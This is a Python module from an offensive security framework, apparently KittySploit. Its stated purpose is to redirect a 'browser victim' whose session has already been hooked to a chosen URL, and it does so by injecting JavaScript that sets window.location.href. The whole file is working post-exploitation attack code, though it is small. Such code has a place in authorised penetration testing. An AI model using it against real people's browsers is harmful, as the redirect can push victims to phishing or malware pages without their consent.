from kittysploit import *
from lib.post.browser.session import BrowserSessionMixin

class Module(Post, BrowserSessionMixin):

    __info__ = {
        "name": "Redirect Browser",
        "description": "Redirect browser victim to a URL",
        "author": "KittySploit Team",
        "browser": Browser.ALL,
        "platform": Platform.ALL,
        "tags": ["browser", "manage", "post"],
        "session_type": SessionType.BROWSER,
    }   
    
    url = OptString("https://kittysploit.com", "URL to redirect to", True)

    def check(self):
        return self.browser_check()

    def run(self):
        return self.send_js(f"window.location.href = '{self.url}';")
